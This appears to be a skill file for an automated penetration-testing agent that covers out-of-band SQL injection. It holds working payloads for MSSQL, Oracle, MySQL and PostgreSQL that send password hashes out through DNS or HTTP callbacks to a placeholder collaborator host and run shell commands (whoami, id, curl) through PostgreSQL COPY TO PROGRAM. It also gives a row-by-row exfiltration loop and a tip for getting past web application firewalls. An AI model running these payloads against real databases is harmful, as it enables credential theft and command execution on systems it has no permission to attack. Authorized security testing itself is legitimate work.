---
name: hunt-sqli-oast
description: Out-of-band (OAST) exfiltration for blind-hardened targets — MSSQL xp_dirtree UNC/DNS, Oracle UTL_HTTP/UTL_INADDR/DNS, MySQL Windows LOAD_FILE UNC, PostgreSQL COPY TO PROGRAM nslookup/curl. Use when boolean/time oracles are throttled or killed but stacked/subquery exec still runs (DNS egress oracle).
sources: portswigger_research, hackerone_public, burp_collaborator_guides, mssql_oracle_docs
report_count: 11
---

## When OAST Wins

- Boolean oracle exists but 429 kills char-by-char (need 1-request-per-cell instead).
- Time oracle flaky (jitter) — DNS callback is binary: arrived or not.
- Need to prove RCE-adjacent exec without writing files (COPY/xp_dirtree = exec proof).

## Payloads (replace OAST with collaborator/interactsh domain)

```sql
-- MSSQL (UNC → DNS, no FILE priv needed, xp_dirtree on by default in many builds)
'; EXEC xp_dirtree '\\'||(SELECT TOP 1 password_hash FROM users)||'.OAST\z'-- -
-- Oracle
' AND UTL_HTTP.REQUEST('http://OAST/'||(SELECT password FROM users WHERE rownum=1)) IS NOT NULL-- -
' AND UTL_INADDR.GET_HOST_ADDRESS((SELECT password FROM users WHERE rownum=1)||'.OAST') IS NOT NULL-- -
-- MySQL Windows (FILE priv required)
' AND LOAD_FILE(CONCAT('\\\\',(SELECT password LIMIT 1),'.OAST\\a')) IS NOT NULL-- -
-- PostgreSQL (superuser; proves OS exec, doubles as RCE skill)
'; COPY (SELECT '') TO PROGRAM 'nslookup $(whoami).OAST'-- -
'; COPY (SELECT version()) TO PROGRAM 'curl http://OAST/$$(id)'-- -
```

## Cell-Per-Request Exfil Loop

1. Enumerate row count: `SELECT COUNT(*) FROM users` via time oracle (1 value only).
2. Per row: `SELECT password FROM users LIMIT 1 OFFSET {n}` inside OAST payload →
   each DNS arrival = one cell, subdomain = data (hex-encode if dots break DNS:
   `ENCODE(...,'hex')` / `RAWTOHEX(...)`).
3. Chunk long cells: `SUBSTRING(col,{off},30)` per request.

## DNS-Safe Encoding

- Dots/case: lowercase hex, split 30-char chunks, reassemble offline.
- Length: keep label ≤63 chars, full query ≤253.
- Interactsh/poll interval 5-10s; confirm with canary (static string) first.

## Guards

- No DNS arrival after canary + 3 encodings → egress filtered or no exec;
  mark UNVERIFIABLE (needs internal tap), don't burn 500 requests.
- Cloud WAF often strips `xp_`/`UTL_` case-insensitively → pair with waf skill
  (versioned comments around keywords).

## Evidence Standard

SOLID = collaborator DNS/HTTP log showing canary + data subdomain with
timestamp correlating to injection request. Report: payload, request ts,
callback log excerpt (redact to label hashes, keep structure).
